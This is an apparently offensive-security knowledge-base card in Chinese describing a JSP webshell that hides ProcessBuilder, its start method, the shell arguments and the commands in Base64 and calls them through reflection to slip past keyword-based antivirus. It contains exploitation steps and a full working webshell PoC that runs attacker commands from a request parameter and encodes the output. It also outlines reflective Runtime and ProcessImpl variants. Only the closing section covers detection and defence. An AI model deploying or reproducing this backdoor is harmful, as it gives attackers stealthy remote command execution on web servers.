---
id: web-java-rce-jsp-reflect-processbuilder-base64-webshell-evasion
title: JSP 反射 ProcessBuilder 免关键字后门：BASE64Decoder 解码类名/方法名/命令，getDeclaredConstructors()[0].newInstance(List) + getMethod(start).invoke，命令与回显全 Base64
type: scenario
domain: web
path: web/java/rce
technique: jsp-reflect-processbuilder-base64-evasion
tags:
- java
- jsp
- webshell
- av-evasion
- reflection
- processbuilder
- base64
- keyword-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1460
  verified_at: '2026-12-21T06:56:32+08:00'
  notes: 已对照原文（含15张截图）核对：BASE64Decoder 解码类名/start/启动参数、getDeclaredConstructors()[0].newInstance(List) + getMethod(start).invoke、命令与回显 Base64 均与原文一致；修正：whoami 的 Base64 按原文截图改为 d2hvYW1p（原卡误写 d2hYW1p），并补充 ProcessBuilder 另有 String... 构造器、getDeclaredConstructors()[0] 顺序不保证的说明。未实机复现。
url: /docs/web/java/rce/web-java-rce-jsp-reflect-processbuilder-base64-webshell-evasion/
draft: false
kb_aliases:
- 反射 ProcessBuilder
- ProcessBuilder-reflect-cmd.jsp
- BASE64Decoder 隐藏类名
- JSP 反射免杀 Base64
- 反射 ProcessBuilder start
- getDeclaredConstructors newInstance List
---

## 一句话结论

JSP 后门可以不走 `Runtime.exec` 也不明文写 `ProcessBuilder`：把 `java.lang.ProcessBuilder`、方法名 `start`、各平台启动参数（`cmd`、`/c`、`/bin/bash`、`-c`）与命令本身全部用 `sun.misc.BASE64Decoder` 在运行时解码，再 `getDeclaredConstructors()[0].newInstance(List)` 构造实例、`getMethod("start").invoke(obj)` 执行；命令输入与回显也都做 Base64——源码中不出现 Runtime/exec/ProcessBuilder/cmd 等明文字面量，请求流量也变成 Base64 文本。

## 原理

- **反射 ProcessBuilder 的调用顺序**（原文示例）：
  1. `Class PB = Class.forName("java.lang.ProcessBuilder")` 取 Class 对象；
  2. `PB.getDeclaredConstructors()[0]` 取构造器（原文注释称其“唯一”；实际 ProcessBuilder 另有 `String...` 重载且数组顺序不保证，稳妥写法是 `getConstructor(new Class[]{List.class})`）；
  3. `constructor.newInstance(list)` 拿到实例（list 内依次是 argv[0]、argv[1]、命令）；
  4. `PB.getMethod("start").invoke(obj)` 执行并返回 `Process`。
- **字符串隐藏**：类名 `amF2YS5sYW5nLlByb2Nlc3NCdWlsZGVy`、方法名 `c3RhcnQ=`、`Y21k`(cmd)、`L2M=`(/c)、`L2Jpbi9iYXNo`(/bin/bash)、`LWM=`(-c) 全部以 Base64 文本出现在源码中，运行时 `new String(decoder.decodeBuffer("..."))` 还原；反射 API 调用本身（Class.forName/getMethod/invoke）成为新的可检出特征。
- **命令与回显 Base64**：请求参数 q 是 Base64 命令（原文示例 `d2hvYW1p` 即 whoami），`encoder.encode(result.getBytes("UTF-8"))` 后回显——请求/响应里看不到明文命令与输出，可顺带对抗只看流量明文的检测。
- **平台判断**：同 ProcessBuilder 直连版，用 `java.io.File.separatorChar` 判断 Windows/Linux 选择 `cmd /c` 或 `/bin/bash -c`。
- **同篇的其他反射变体**：反射 Runtime（`Class.forName` 类名 `java.lang.Runtime` 与 `getRuntime`/`exec` 用 byte[] 拼出，`getMethod("exec", String.class).invoke(...)`）；反射 `java.lang.ProcessImpl.start`（五参 `String[], Map, String, Redirect[], boolean` + `setAccessible(true)`，但参数类型引用 `ProcessBuilder.Redirect` 仍会出现 ProcessBuilder 关键字，原文只作可行性）；类加载机制变体 `ClassLoader.getSystemClassLoader().loadClass("java.lang.Runtime")` 替代 `Class.forName`。
- **边界**：反射只是把 Runtime/exec/ProcessBuilder 关键字换成 Class.forName/getMethod/invoke，不改变进程创建本质；D 盾类工具仍可能把反射链判为可疑；行为监控与 RASP 可发现子进程。

## 触发条件

- 目标为 Tomcat 等 JSP 容器，可写 JSP；JDK 提供 `sun.misc.BASE64Decoder/Encoder`（JDK 8 及以前）。
- 静态查杀只看 Runtime/exec/ProcessBuilder 等明文关键字，未覆盖反射链。
- 攻击者可发送 Base64 命令并自行解码回显。

## 利用步骤

1. 写入如下 JSP，类名/方法名/启动参数的 Base64 写死在声明区 `<%! %>`。
2. 把命令 Base64 后作为参数 q 提交（如 whoami → `d2hvYW1p`）。
3. 页面回显 Base64 文本，本地解码即命令输出。

## PoC

```jsp
<%@ page pageEncoding="UTF-8" %>
<%@ page import="java.util.List" %>
<%@ page import="java.util.Scanner" %>
<%@ page import="java.util.ArrayList" %>
<%@ page import="sun.misc.BASE64Encoder" %>
<%@ page import="sun.misc.BASE64Decoder" %>
<HTML>
<title>Just For Fun</title>
<BODY>
<FORM METHOD=POST ACTION='#'>
    <INPUT name='q' type=text>
    <INPUT type=submit value='Fly'>
</FORM>

<%!
    public static String getPicture(String str) throws Exception {
        List<String> list = new ArrayList<>();
        BASE64Decoder decoder = new BASE64Decoder();
        BASE64Encoder encoder = new BASE64Encoder();
        String fileSeparator = String.valueOf(java.io.File.separatorChar);
        if(fileSeparator.equals("\\")){
            list.add(new String(decoder.decodeBuffer("Y21k")));
            list.add(new String(decoder.decodeBuffer("L2M=")));
        }else{
            list.add(new String(decoder.decodeBuffer("L2Jpbi9iYXNo")));
            list.add(new String(decoder.decodeBuffer("LWM=")));
        }
        list.add(new String(decoder.decodeBuffer(str)));
        Class PB = Class.forName(new String(decoder.decodeBuffer("amF2YS5sYW5nLlByb2Nlc3NCdWlsZGVy")));
        Process s = (Process) PB.getMethod(new String(decoder.decodeBuffer("c3RhcnQ="))).invoke(PB.getDeclaredConstructors()[0].newInstance(list));
        Scanner sc = new Scanner(s.getInputStream()).useDelimiter("\\A");
        String result = "";
        result = sc.hasNext() ? sc.next() : result;
        sc.close();
        return encoder.encode(result.getBytes("UTF-8"));
    }
%>

<%
    String name ="Input Nothing";
    String query = request.getParameter("q");
    if(query != null) {
        name = getPicture(query);
    }
%>

<pre>
<%= name %>
</pre>
</BODY>
</HTML>
```

关键两行的可读等价：

```java
Class PB = Class.forName("java.lang.ProcessBuilder");
Constructor constructor = PB.getDeclaredConstructors()[0];       // 或 getConstructor(new Class[]{List.class})
Method m = PB.getMethod("start");
Object obj = constructor.newInstance(list);                       // list = [argv0, argv1, command]
Process process = (Process) m.invoke(obj);
```

## 变体与关联

- 同文 Runtime 反射变体：`Class.forName(<byte[]拼出的 java.lang.Runtime>)` → `getMethod("getRuntime").invoke(null, ...)` → `getMethod("exec", String.class).invoke(...)`；与 [[web-java-rce-jsp-webshell-reflection-string-obfuscation-evasion]]（反转/凯撒移位隐藏字符串）同属 JSP 反射免关键字场景。
- 类加载机制变体：把 `Class.forName("java.lang.Runtime")` 换成 `ClassLoader.getSystemClassLoader().loadClass("java.lang.Runtime")`；取 Class 的四种方法（类.class、对象.getClass()、Class.forName、ClassLoader.loadClass）中后两种能接受字符串、可藏字面量。
- ProcessImpl 反射：`Class.forName("java.lang.ProcessImpl")` + `getDeclaredMethod("start", String[].class, Map.class, String.class, Redirect[].class, boolean.class)` + `setAccessible(true)` + `invoke(null, cmdarray, env, dir, redirects, true)`；因签名引用 ProcessBuilder.Redirect 仍出现 ProcessBuilder 关键字。相关卡：[[web-java-rce-processimpl-constructor-reflect-exec]]、[[web-java-rce-methodaccessor-invoke-processimpl-reflection-bypass]]。
- [[web-java-rce-jsp-processbuilder-bytearray-string-evasion]]：同文 ProcessBuilder 直连 + byte[] 拆串版。
- [[web-java-classloader-urlclassloader-remote-jar-jsp-oneliner]]：同文末尾的 URLClassLoader 远程类加载一句话（`Class.forName` 三参数形式）。

## 检测与防御

- 检测：搜 `Class.forName` + `getDeclaredConstructors`/`getMethod` + `invoke` 反射链，`sun.misc.BASE64Decoder`/长 Base64 常量串；请求参数与响应呈 Base64（疑似加密命令通道）；运行期 JSP 进程拉起 cmd.exe//bin/sh；字节码中常量字符串解码还原。
- 防御：RASP 与进程创建行为监控（父进程为 Tomcat 的 shell）；web 目录只读、禁写 JSP；文件完整性监控与 webshell 扫描；对反射 API 组合作二次研判而非仅关键字。
